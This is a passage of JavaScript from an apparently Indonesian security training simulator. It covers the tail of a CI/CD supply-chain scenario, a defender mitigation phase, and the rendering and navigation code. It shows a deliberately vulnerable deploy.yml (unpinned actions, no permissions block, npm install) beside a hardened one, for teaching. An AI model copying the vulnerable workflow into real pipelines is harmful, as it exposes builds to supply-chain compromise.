        { icon:'👁️', title:'Sulit Dideteksi', sev:'high', desc:'Pipeline tetap hijau, deploy sukses. Attacker jalankan payload sebelum checkout dimulai — tidak ada log mencurigakan.' },
      ]
    }
  },
  // ─── Phase 5: Mitigasi ───────────────────────────────────────────────────
  {
    title: 'Mitigasi: Hardening CI/CD Pipeline',
    role: 'defender',
    content: {
      type: 'mitigation',
      compare: {
        bad: {
          label: '❌ VULNERABLE — deploy.yml',
          lines: [
            { t: '# Tidak ada permissions block', bad:true },
            { t: '- uses: actions/checkout@v3', bad:true },
            { t: '- uses: actions/setup-node@v4', bad:true },
            { t: '- run: npm install', bad:true },
            { t: '- uses: rtCamp/notify@master', bad:true },
          ]
        },
        good: {
          label: '✓ SECURE — deploy.yml dengan SHA pins',
          lines: [
            { t: 'permissions:', good:true },
            { t: '  contents: read  # least privilege', good:true },
            { t: '- uses: actions/checkout@11bd71901...  # v4.2.2', good:true },
            { t: '- uses: actions/setup-node@39370e39... # v4.1.0', good:true },
            { t: '- run: npm audit --audit-level=high', good:true },
            { t: '- run: npm ci', good:true },
            { t: '- uses: rtCamp/notify@4e5fb42d...      # v2.3.0', good:true },
          ]
        }
      },
      checks: [
        { icon:'✓', title:'Pin semua action ke SHA commit', desc:'SHA tidak bisa di-overwrite. Gunakan: actions/checkout@11bd71901... bukan @v3.' },
        { icon:'✓', title:'Tambahkan permissions: least privilege', desc:'Hanya izinkan permissions yang benar-benar dibutuhkan. Hindari write-all.' },
        { icon:'✓', title:'Gunakan environment protection', desc:'environment: production → deploy butuh manual approval dari reviewer.' },
        { icon:'✓', title:'Ganti npm install dengan npm ci', desc:'npm ci menggunakan lockfile — deterministik dan tidak resolve ulang dependencies.' },
        { icon:'✓', title:'Jalankan npm audit di setiap build', desc:'Block merge jika ada vulnerability high/critical di dependencies.' },
        { icon:'✓', title:'Tools: Dependabot / Renovate', desc:'Auto-update SHA pins saat ada release baru — tidak perlu manual update.' },
      ]
    }
  },
  ]
},

]; // end BUGS

// ── State ──────────────────────────────────────────────────────────────────────
let currentBug   = 0;
let currentPhase = 0;
let revealed     = false;
let activeGhFile = 0;

// ── Renderers ──────────────────────────────────────────────────────────────────

const GH_FAKE_COMMITS = {
  'requirements.txt':            { msg:'chore: update dependencies',         time:'2 hours ago',  author:'dev-bot',      sha:'a3f8b21' },
  'app.py':                      { msg:'feat: add payment endpoint',          time:'2 hours ago',  author:'john-dev',     sha:'a3f8b21' },
  '.env':                        { msg:'fix: add required env vars',          time:'3 days ago',   author:'admin',        sha:'c9d1e44' },
  'package.json':                { msg:'chore: bump package versions',        time:'5 hours ago',  author:'ci-bot',       sha:'b7a2c33' },
  'updater.py':                  { msg:'feat: implement auto-updater',        time:'1 day ago',    author:'alice',        sha:'e2f9a17' },
  'version.json':                { msg:'release: v2.0.1',                     time:'1 day ago',    author:'release-bot',  sha:'e2f9a17' },
  '.github/workflows/deploy.yml':{ msg:'ci: add deploy workflow',             time:'4 days ago',   author:'bob',          sha:'d5c8b22' },
  'action.yml':                  { msg:'chore: update compatibility',         time:'6 hours ago',  author:'actions-bot',  sha:'f1a3c55' },
};

const ICON_FILE   = `<svg width="16" height="16" viewBox="0 0 16 16" fill="#7d8590"><path d="M3.75 1.5a.25.25 0 00-.25.25v11.5c0 .138.112.25.25.25h8.5a.25.25 0 00.25-.25V6H9.75A1.75 1.75 0 018 4.25V1.5H3.75zm5.75.56v2.19c0 .138.112.25.25.25h2.19L9.5 2.06zM2 1.75C2 .784 2.784 0 3.75 0h5.086c.464 0 .909.184 1.237.513l3.414 3.414c.329.328.513.773.513 1.237v8.086A1.75 1.75 0 0112.25 15h-8.5A1.75 1.75 0 012 13.25V1.75z"/></svg>`;
const ICON_FOLDER = `<svg width="16" height="16" viewBox="0 0 16 16" fill="#8b949e"><path d="M1.75 1A1.75 1.75 0 000 2.75v10.5C0 14.216.784 15 1.75 15h12.5A1.75 1.75 0 0016 13.25v-8.5A1.75 1.75 0 0014.25 3h-6.5L6.25 1.5H1.75z"/></svg>`;
const ICON_OCTOCAT = `<svg class="gh-octocat" height="24" viewBox="0 0 16 16" fill="#e6edf3"><path d="M8 0c4.42 0 8 3.58 8 8a8.013 8.013 0 01-5.45 7.59c-.4.08-.55-.17-.55-.38 0-.27.01-1.13.01-2.2 0-.75-.25-1.23-.54-1.48 1.78-.2 3.65-.88 3.65-3.95 0-.88-.31-1.59-.82-2.15.08-.2.36-1.02-.08-2.12 0 0-.67-.22-2.2.82-.64-.18-1.32-.27-2-.27-.68 0-1.36.09-2 .27-1.53-1.03-2.2-.82-2.2-.82-.44 1.1-.16 1.92-.08 2.12-.51.56-.82 1.28-.82 2.15 0 3.06 1.86 3.75 3.64 3.95-.23.2-.44.55-.51 1.07-.46.21-1.61.55-2.33-.66-.15-.24-.6-.83-1.23-.82-.67.01-.27.38.01.53.34.19.73.9.82 1.13.16.45.68 1.31 2.69.94 0 .67.01 1.3.01 1.49 0 .21-.15.45-.55.38A7.995 7.995 0 010 8c0-4.42 3.58-8 8-8z"/></svg>`;

function renderGithub(content) {
  activeGhFile = -1;
  $('phase-content').className = 'phase-content gh-mode';

  const parts  = (content.repo ?? 'owner/repo').split('/').map(s => s.trim());
  const owner  = parts[0] ?? 'owner';
  const repo   = parts[1] ?? 'repo';
  const branch = content.branch ?? 'main';

  const el = document.createElement('div');
  el.className = 'gh-sim fade-in';
  el.innerHTML = `
    <!-- GitHub Navbar -->
    <div class="gh-navbar">
      <div class="gh-nav-left">
        ${ICON_OCTOCAT}
        <div class="gh-nav-crumb">
          <span class="gh-nav-owner">${escHtml(owner)}</span>
          <span class="gh-nav-sep">/</span>
          <span class="gh-nav-repo">${escHtml(repo)}</span>
        </div>
      </div>
      <div class="gh-nav-links">
        <span class="gh-nav-link">Pull requests</span>
        <span class="gh-nav-link">Issues</span>
        <span class="gh-nav-link">Marketplace</span>
        <span class="gh-nav-link">Explore</span>
      </div>
      <div class="gh-nav-right">
        <div class="gh-nav-icon">🔔</div>
        <div class="gh-nav-icon" style="background:#58a6ff;color:#0d1117;font-weight:700">V</div>
      </div>
    </div>
    <!-- Repo header -->
    <div class="gh-repo-hd">
      <div class="gh-repo-id">
        <div class="gh-owner-avatar-sm">👤</div>
        <span class="gh-owner-link">${escHtml(owner)}</span>
        <span class="gh-sep-slash">/</span>
        <span class="gh-repo-link">${escHtml(repo)}</span>
        <span class="gh-public-badge">Public</span>
      </div>
      <div class="gh-repo-actions">
        <button class="gh-action-btn">👁 Watch <span class="gh-action-count">14</span> ▾</button>
        <button class="gh-action-btn">
          <svg width="14" height="14" viewBox="0 0 16 16" fill="currentColor"><path d="M5 5.372v.878c0 .414.336.75.75.75h4.5a.75.75 0 00.75-.75v-.878a2.25 2.25 0 111.5 0v.878a2.25 2.25 0 01-2.25 2.25h-1.5v2.128a2.251 2.251 0 11-1.5 0V8.5h-1.5A2.25 2.25 0 013.5 6.25v-.878a2.25 2.25 0 111.5 0zM5 3.25a.75.75 0 10-1.5 0 .75.75 0 001.5 0zm6.75.75a.75.75 0 100-1.5.75.75 0 000 1.5zm-3 8.75a.75.75 0 10-1.5 0 .75.75 0 001.5 0z"/></svg>
          Fork <span class="gh-action-count">38</span> ▾
        </button>
        <button class="gh-action-btn">☆ Star <span class="gh-action-count">247</span> ▾</button>
      </div>
    </div>
    <!-- Tab bar -->
    <div class="gh-tabs">
      <button class="gh-tab-item active">
        <svg width="14" height="14" viewBox="0 0 16 16" fill="currentColor"><path d="M2 2.5A2.5 2.5 0 014.5 0h8.75a.75.75 0 01.75.75v12.5a.75.75 0 01-.75.75h-2.5a.75.75 0 110-1.5h1.75v-2h-8a1 1 0 00-.714 1.7.75.75 0 01-1.072 1.05A2.495 2.495 0 012 11.5v-9zm10.5-1V9h-8c-.356 0-.694.074-1 .208V2.5a1 1 0 011-1h8z"/></svg>
        Code
      </button>
      <button class="gh-tab-item">
        <svg width="14" height="14" viewBox="0 0 16 16" fill="currentColor"><path d="M8 9.5a1.5 1.5 0 100-3 1.5 1.5 0 000 3z"/><path d="M8 0a8 8 0 100 16A8 8 0 008 0zM1.5 8a6.5 6.5 0 1113 0 6.5 6.5 0 01-13 0z"/></svg>
        Issues <span class="gh-tab-count">3</span>
      </button>
      <button class="gh-tab-item">
        <svg width="14" height="14" viewBox="0 0 16 16" fill="currentColor"><path d="M7.177 3.073L9.573.677A.25.25 0 0110 .854V2.5h1A2.5 2.5 0 0113.5 5v5.628a2.251 2.251 0 11-1.5 0V5a1 1 0 00-1-1h-1v1.646a.25.25 0 01-.427.177L7.177 3.427a.25.25 0 010-.354zM0 7.5A2.5 2.5 0 012.5 5h1a.75.75 0 010 1.5h-1A1 1 0 001.5 7.5v5.628a2.251 2.251 0 11-1.5 0V7.5z"/></svg>
        Pull requests <span class="gh-tab-count">1</span>
      </button>
      <button class="gh-tab-item">⚡ Actions</button>
      <button class="gh-tab-item">🛡 Security</button>
      <button class="gh-tab-item">⚙ Settings</button>
    </div>
    <!-- Main content area -->
    <div class="gh-main" id="gh-main"></div>`;

  $('phase-content').innerHTML = '';
  $('phase-content').appendChild(el);
  renderGhFileList(content, branch);
}

function renderGhFileList(content, branch) {
  branch = branch ?? content.branch ?? 'main';
  const ghMain = document.getElementById('gh-main');
  if (!ghMain) return;

  const latestCmt = GH_FAKE_COMMITS[content.files[0]?.name]
    ?? { msg:'initial commit', time:'1 day ago', author:'dev-bot', sha:'abc1234' };

  const rowsHTML = content.files.map((f, i) => {
    const fc   = GH_FAKE_COMMITS[f.name] ?? { msg:'update files', time:'1 day ago', sha:'abc1234' };
    const icon = (f.name.includes('/') && !f.name.startsWith('.')) ? ICON_FOLDER : ICON_FILE;
    return `<div class="gh-file-row" data-fi="${i}">
      <div class="gh-file-cell">${icon}<span class="gh-file-name-text">${escHtml(f.name)}</span></div>
      <span class="gh-file-commit-col">${escHtml(fc.msg)}</span>
      <span class="gh-file-time-col">${fc.time}</span>
    </div>`;
  }).join('');

  ghMain.innerHTML = `
    <div class="gh-branch-bar">
      <button class="gh-branch-select">
        <svg width="14" height="14" viewBox="0 0 16 16" fill="#7d8590"><path d="M9.5 3.25a2.25 2.25 0 113 2.122V6A2.5 2.5 0 0110 8.5H6a1 1 0 00-1 1v1.128a2.251 2.251 0 11-1.5 0V5.372a2.25 2.25 0 111.5 0v1.836A2.492 2.492 0 016 7h4a1 1 0 001-1v-.628A2.25 2.25 0 019.5 3.25z"/></svg>
        ${escHtml(branch)} <span class="gh-branch-arrow">▾</span>
      </button>
      <div class="gh-branch-actions">
        <button class="gh-outline-btn">Go to file</button>
        <button class="gh-outline-btn">Add file ▾</button>
        <button class="gh-code-dl-btn">⬇ Code ▾</button>
      </div>
    </div>
    <div class="gh-commit-bar">
      <div class="gh-commit-avatar">👤</div>
      <span class="gh-commit-author">${escHtml(latestCmt.author)}</span>
      <span class="gh-commit-msg-text">${escHtml(latestCmt.msg)}</span>
      <span class="gh-commit-time">${latestCmt.time}</span>
      <span class="gh-commit-sha">${latestCmt.sha}</span>
    </div>
    <div class="gh-file-list">${rowsHTML}</div>`;

  ghMain.querySelectorAll('.gh-file-row').forEach(row => {
    row.addEventListener('click', () => {
      activeGhFile = parseInt(row.dataset.fi);
      renderGhFile(content, activeGhFile);
    });
  });
}

function renderGhFile(content, fi) {
  const ghMain = document.getElementById('gh-main');
  if (!ghMain || fi < 0) return;

  const file = content.files[fi];
  const byteCount = file.lines.reduce((s, ln) => s + (ln.t?.length ?? 0), 0);

  let vulnNum = 0;
  const linesHTML = file.lines.map((ln, idx) => {
    const isVuln  = !!ln.vuln;
    const cls     = isVuln && revealed ? 'vuln-shown' : '';
    const textCls = ln.cls ? ` class="${ln.cls}"` : '';

    let calloutHTML = '';
    if (isVuln && revealed) {
      vulnNum++;
      const noteRaw  = (ln.note ?? '').replace(/^⚠\s*/, '');
      const shortLbl = noteRaw.split('—')[0].split('!')[0].replace(/^(Tidak|Langsung|Setiap)\s+/i, '').trim();
      calloutHTML = `
        <div class="vuln-callout">
          <div class="vuln-callout-hd">
            <div class="vuln-step-circle">${vulnNum}</div>
            <span class="vuln-callout-label">Bug #${vulnNum} — ${escHtml(shortLbl)}</span>
            <span class="vuln-sev-badge">HIGH</span>
          </div>
          <div class="vuln-callout-body">⚠ ${escHtml(noteRaw)}</div>
        </div>`;
    }

    return `<div class="code-line ${cls}">
      <span class="code-ln">${idx + 1}</span>
      <span class="code-content"${textCls}>${escHtml(ln.t ?? '')}</span>
    </div>${calloutHTML}`;
  }).join('');

  const parts = (content.repo ?? '').split('/').map(s => s.trim());

  ghMain.innerHTML = `
    <div class="gh-breadcrumb">
      <svg width="13" height="13" viewBox="0 0 16 16" fill="#7d8590"><path d="M2 2.5A2.5 2.5 0 014.5 0h8.75a.75.75 0 01.75.75v12.5a.75.75 0 01-.75.75h-2.5a.75.75 0 110-1.5h1.75v-2h-8a1 1 0 00-.714 1.7.75.75 0 01-1.072 1.05A2.495 2.495 0 012 11.5v-9zm10.5-1V9h-8c-.356 0-.694.074-1 .208V2.5a1 1 0 011-1h8z"/></svg>
      <span class="gh-bc-repo" id="gh-back">${escHtml(parts[0] ?? '')}</span>
      <span class="gh-bc-sep">/</span>
      <span class="gh-bc-repo" id="gh-back2">${escHtml(parts[1] ?? '')}</span>
      <span class="gh-bc-sep">/</span>
      <span class="gh-bc-file">${escHtml(file.name)}</span>
    </div>
    <div class="gh-file-info-bar">
      <div class="gh-file-meta-info">
        <span>${file.lines.length} lines</span>
        <span>${byteCount} Bytes</span>
        ${revealed ? `<span style="color:#f85149;font-weight:600">${vulnNum} kerentanan ditemukan ⚠</span>` : ''}
      </div>
      <div class="gh-file-action-btns">
        <button class="gh-file-btn">Raw</button>
        <button class="gh-file-btn">📋 Copy</button>
        <button class="gh-file-btn">✎ Edit</button>
      </div>
    </div>
    <div class="gh-code-view">
      <div class="gh-code">${linesHTML}</div>
    </div>`;

  ['gh-back','gh-back2'].forEach(id => {
    document.getElementById(id)?.addEventListener('click', () => {
      activeGhFile = -1;
      renderGhFileList(content);
    });
  });
}

function renderAttackerSetup(content) {
  const el = document.createElement('div');
  el.className = 'attacker-wrap fade-in';

  const diagramHTML = content.diagram
    ? `<div class="atk-diagram">${escHtml(content.diagram)
        .replace(/\[.+?\]/g, m => `<span class="hi">${m}</span>`)
      }</div>`
    : '';

  el.innerHTML = `
    <div class="atk-terminal">
      ${diagramHTML}
      ${termPanel('attacker@kali — terminal', 'red-border')}
    </div>
    <div class="atk-file">
      <div class="term-panel purple-border" style="flex:1">
        <div class="term-header">
          <span class="dot r"></span><span class="dot y"></span><span class="dot g"></span>
          <span class="term-title">${escHtml(content.fileTitle ?? 'malicious file')}</span>
        </div>
        <div class="gh-code" style="padding:10px 0;font-size:.78em;line-height:1.8">
          ${(content.fileLines ?? []).map((ln, i) =>
            `<div class="code-line">
              <span class="code-ln">${i+1}</span>
              <span class="code-content${ln.cls ? ' '+ln.cls : ''}">${escHtml(ln.t ?? '')}</span>
            </div>`
          ).join('')}
        </div>
      </div>
    </div>`;

  $('phase-content').innerHTML = '';
  $('phase-content').appendChild(el);

  animTerm(el.querySelector('.term-body'), content.termLines ?? []);
}

function renderDemo(content) {
  const el = document.createElement('div');
  el.className = 'demo-wrap fade-in';
  el.innerHTML = termPanel(content.left.title, content.left.cls ?? '')
               + termPanel(content.right.title, content.right.cls ?? '');

  $('phase-content').innerHTML = '';
  $('phase-content').appendChild(el);

  const [leftEl, rightEl] = el.querySelectorAll('.term-body');
  Promise.all([
    animTerm(leftEl, content.left.lines),
    animTerm(rightEl, content.right.lines),
  ]);
}

function renderImpact(content) {
  const cardsHTML = content.items.map(item => `
    <div class="impact-card ${item.sev}">
      <div class="impact-icon">${item.icon}</div>
      <div class="impact-badge ${item.sev}">${item.sev.toUpperCase()}</div>
      <div class="impact-item-title">${item.title}</div>
      <div class="impact-desc">${item.desc}</div>
    </div>`).join('');

  $('phase-content').innerHTML = `
    <div class="impact-wrap fade-in">
      <div class="impact-label">Apa yang bisa dilakukan attacker?</div>
      <div class="impact-grid">${cardsHTML}</div>
    </div>`;
}

function renderMitigation(content) {
  const { bad, good } = content.compare;

  const codeBlock = (lines) => lines.map((ln, i) => {
    const cls = ln.bad ? 'vuln-shown' : (ln.good ? '' : '');
    const note = ln.bad ? `data-note="❌ Vulnerable"` : '';
    const contentCls = ln.good ? ' ok' : (ln.bad ? ' err' : '');
    return `<div class="code-line ${cls}">
      <span class="code-ln">${i+1}</span>
      <span class="code-content${contentCls}"${note}>${escHtml(ln.t ?? '')}</span>
    </div>`;
  }).join('');

  const checksHTML = content.checks.map(c => `
    <div class="check-item">
      <span class="check-icon">${c.icon}</span>
      <div class="check-text"><strong>${c.title}</strong><span>${c.desc}</span></div>
    </div>`).join('');

  $('phase-content').innerHTML = `
    <div class="mitig-wrap fade-in">
      <div class="mitig-section">Perbandingan Kode</div>
      <div class="mitig-compare">
        <div class="mitig-side">
          <div class="mitig-label bad">${bad.label}</div>
          <div class="mitig-code bad gh-code" style="font-size:.78em;line-height:1.8">${codeBlock(bad.lines)}</div>
        </div>
        <div class="mitig-side">
          <div class="mitig-label good">${good.label}</div>
          <div class="mitig-code good gh-code" style="font-size:.78em;line-height:1.8">${codeBlock(good.lines)}</div>
        </div>
      </div>
      <div class="mitig-section" style="margin-top:4px">Checklist Pencegahan</div>
      <div class="checklist">${checksHTML}</div>
    </div>`;
}

// ── Navigation ─────────────────────────────────────────────────────────────────

function showHome() {
  document.body.className = '';
  $('home-screen').style.display = '';
  $('phase-shell').classList.remove('visible');
  $('btn-home').style.display = 'none';
  $('current-bug-label').style.display = 'none';
  $('current-bug-label').textContent = '';
}

function startBug(i) {
  currentBug   = i;
  currentPhase = 0;
  revealed     = false;
  $('home-screen').style.display = 'none';
  $('phase-shell').classList.add('visible');
  $('btn-home').style.display = '';
  renderPhase();
}

// ── Phase Rendering ────────────────────────────────────────────────────────────

function renderPhase() {
  revealed = false;
  animRunning = false;
  $('phase-content').className = 'phase-content'; // reset gh-mode

  const bug   = BUGS[currentBug];
  const phase = bug.phases[currentPhase];
  const total = bug.phases.length;

  // Body role class for color theming
  document.body.className = 'role-' + (phase.role ?? 'analyst');

  // Topbar label
  const lbl = $('current-bug-label');
  lbl.textContent = `${bug.label}: ${bug.name}`;
  lbl.style.display = '';

  // Stepper
  const stepperHTML = bug.phases.map((p, i) => {
    const cls  = i < currentPhase ? 'done' : (i === currentPhase ? 'active' : '');
    const icon = i < currentPhase ? '✓' : (i + 1);
    const lineHTML = i < total - 1
      ? `<div class="step-line${i < currentPhase ? ' done' : ''}"></div>` : '';
    return `<div class="step-wrap">
      <div class="step ${cls}">
        <div class="step-circle">${icon}</div>
        <div class="step-label">${p.title}</div>
      </div>${lineHTML}
    </div>`;
  }).join('');
  $('stepper').innerHTML = stepperHTML;

  // Reveal button
  const revealBtn = $('btn-reveal');
  if (phase.revealable) {
    revealBtn.classList.remove('hidden');
    revealBtn.textContent = '🔍 Reveal Bugs';
    revealBtn.disabled = false;
  } else {
    revealBtn.classList.add('hidden');
  }

  // Prev / Next
  $('btn-prev').disabled = currentPhase === 0;
  $('btn-next').disabled = false;
  $('btn-next').textContent = currentPhase === total - 1 ? '← Back to Menu' : 'Next ▶';

  // Phase banner
  const roleMap = {
    analyst:  '🔍 Security Analyst',
    attacker: '☠ Attacker POV',
    defender: '🛡 Defender',
  };
  const rolePill = roleMap[phase.role] ?? roleMap.analyst;
  const qHTML    = phase.question
    ? `<div class="banner-question">💬 <strong>Pertanyaan untuk peserta:</strong> ${phase.question}</div>` : '';
  const descHTML = phase.desc ? `<div class="banner-desc">${phase.desc}</div>` : '';

  $('phase-banner').innerHTML = `
    <div class="banner-row">
      <div class="role-pill">${rolePill}</div>
      <div class="banner-content">
        <div class="banner-title">${phase.title}</div>
        ${descHTML}
        ${qHTML}
      </div>
    </div>`;

  // Content
  switch (phase.content.type) {
    case 'github':         renderGithub(phase.content);       break;
    case 'attacker-setup': renderAttackerSetup(phase.content); break;
    case 'demo':           renderDemo(phase.content);          break;
    case 'impact':         renderImpact(phase.content);        break;
    case 'mitigation':     renderMitigation(phase.content);    break;
  }
}

// ── Controls ───────────────────────────────────────────────────────────────────

$('btn-home').addEventListener('click', () => { if (!animRunning) showHome(); });

$('btn-reveal').addEventListener('click', () => {
  revealed = true;
  $('btn-reveal').disabled = true;
  $('btn-reveal').textContent = '✓ Bugs Revealed';
  const phase = BUGS[currentBug].phases[currentPhase];
  if (phase.content.type === 'github') {
    if (activeGhFile >= 0) {
      renderGhFile(phase.content, activeGhFile);
    } else {
      const firstVulnIdx = phase.content.files.findIndex(f => f.lines.some(l => l.vuln));
      if (firstVulnIdx >= 0) {
        activeGhFile = firstVulnIdx;
        renderGhFile(phase.content, firstVulnIdx);
      }
    }
  }
});

$('btn-prev').addEventListener('click', () => {
  if (animRunning) return;
  if (currentPhase > 0) { currentPhase--; renderPhase(); }
});

$('btn-next').addEventListener('click', () => {
  if (animRunning) return;
  const total = BUGS[currentBug].phases.length;
  if (currentPhase < total - 1) {
    currentPhase++;
    renderPhase();
  } else {
    showHome();
  }
});

// ── Helpers ────────────────────────────────────────────────────────────────────

function escHtml(s) {
  return String(s)
    .replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;')
    .replace(/"/g,'&quot;');
}

// ── Init ───────────────────────────────────────────────────────────────────────

document.querySelectorAll('.home-card').forEach(card => {
  card.addEventListener('click', () => startBug(parseInt(card.dataset.bug)));
});

showHome();
